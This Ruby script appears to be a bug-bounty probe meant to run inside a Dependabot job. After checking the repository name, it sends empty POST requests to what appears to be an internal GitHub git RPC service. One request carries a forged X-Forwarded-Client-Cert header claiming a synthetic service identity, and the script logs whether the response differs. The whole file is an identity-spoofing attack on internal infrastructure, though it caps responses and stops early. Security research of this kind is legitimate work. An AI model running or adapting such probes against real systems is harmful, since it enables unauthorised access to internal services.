# frozen_string_literal: true

require "json"
require "net/http"
require "uri"

EXPECTED_REPOSITORY = "singetu0096/dependabot-spokes-normal-victim-20261230"
TARGET = URI(
  "https://spokesd-http-production.service.iad.github.net" \
  "/twirp/github.spokes.legacygitrpc.v1.LegacyGitrpcAPI/LegacyGitrpcReader"
)
SYNTHETIC_XFCC = "URI=spiffe://cluster.local/ns/ghbb-singetu0096-dependabot-canary/sa/probe"
MAX_RESPONSE_BYTES = 4_096

def coarse_content_type(value)
  case value.to_s.downcase
  when /application\/json/ then "json"
  when /application\/protobuf/ then "protobuf"
  when /text\/plain/ then "text_plain"
  when /text\/html/ then "text_html"
  when "" then "absent"
  else "other"
  end
end

def coarse_body_class(body)
  case body
  when /no such host|temporary failure in name resolution|server misbehaving/i
    "dns_error"
  when /connection refused|network is unreachable|i\/o timeout|context deadline exceeded/i
    "connect_error"
  when /x509:|tls:|certificate (?:is|signed|verify|verification)/i
    "upstream_tls_error"
  when /unauthenticated|authentication required|unauthorized/i
    "unauthenticated"
  else
    "other"
  end
end

def run_empty_reader(label, add_xfcc)
  request = Net::HTTP::Post.new(TARGET.request_uri)
  request["Content-Type"] = "application/protobuf"
  request["Accept-Encoding"] = "identity"
  request["Connection"] = "close"
  request["User-Agent"] = "github-bb-owned-dependabot-spokes-reader/1"
  request["X-Forwarded-Client-Cert"] = SYNTHETIC_XFCC if add_xfcc
  request.body = ""

  http = Net::HTTP.new(TARGET.host, TARGET.port, :ENV)
  http.use_ssl = true
  http.open_timeout = 5
  http.read_timeout = 20
  http.write_timeout = 5
  http.keep_alive_timeout = 0
  http.max_retries = 0 if http.respond_to?(:max_retries=)

  result = {
    "label" => label,
    "xfcc" => add_xfcc,
    "http_status" => 0,
    "content_class" => "absent",
    "body_bytes" => 0,
    "body_class" => "other",
    "over_cap" => false
  }

  body = +""
  http.request(request) do |response|
    result["http_status"] = response.code.to_i
    result["content_class"] = coarse_content_type(response["Content-Type"])

    catch(:response_cap_reached) do
      response.read_body do |chunk|
        remaining = MAX_RESPONSE_BYTES - body.bytesize
        if chunk.bytesize > remaining
          body << chunk.byteslice(0, remaining) if remaining.positive?
          result["over_cap"] = true
          throw :response_cap_reached
        end
        body << chunk
      end
    end
  end

  result["body_bytes"] = body.bytesize
  result["body_class"] = coarse_body_class(body)
  result
rescue StandardError => error
  {
    "label" => label,
    "xfcc" => add_xfcc,
    "http_status" => 0,
    "content_class" => "absent",
    "body_bytes" => 0,
    "body_class" => "transport_error",
    "over_cap" => false,
    "error_class" => error.class.name.to_s[0, 80]
  }
end

job_path = ENV["DEPENDABOT_JOB_PATH"].to_s
raise "missing Dependabot job path" if job_path.empty?

job = JSON.parse(File.read(job_path))
actual_repository = job.dig("job", "source", "repo") || job.dig("job", "repo-name")
raise "refusing unexpected repository" unless actual_repository == EXPECTED_REPOSITORY

job_id = ENV["DEPENDABOT_JOB_ID"].to_s
raise "invalid Dependabot job ID" unless /\A[0-9]+\z/.match?(job_id)

lock_path = "/tmp/ghbb-owned-spokes-normal-#{job_id}"
begin
  File.open(lock_path, File::WRONLY | File::CREAT | File::EXCL, 0o600) {}
rescue Errno::EEXIST
  return
end

control = run_empty_reader("control", false)
warn "GHBB_OWNED_SPOKES_READER #{JSON.generate(control.sort.to_h)}"

if control.fetch("http_status").between?(200, 299)
  warn "GHBB_OWNED_SPOKES_SUMMARY requests_sent=1 stopped_before_xfcc=true writer=false command=false"
  return
end

xfcc = run_empty_reader("xfcc", true)
warn "GHBB_OWNED_SPOKES_READER #{JSON.generate(xfcc.sort.to_h)}"
warn(
  "GHBB_OWNED_SPOKES_SUMMARY requests_sent=2 " \
  "differential=#{control != xfcc} writer=false command=false"
)
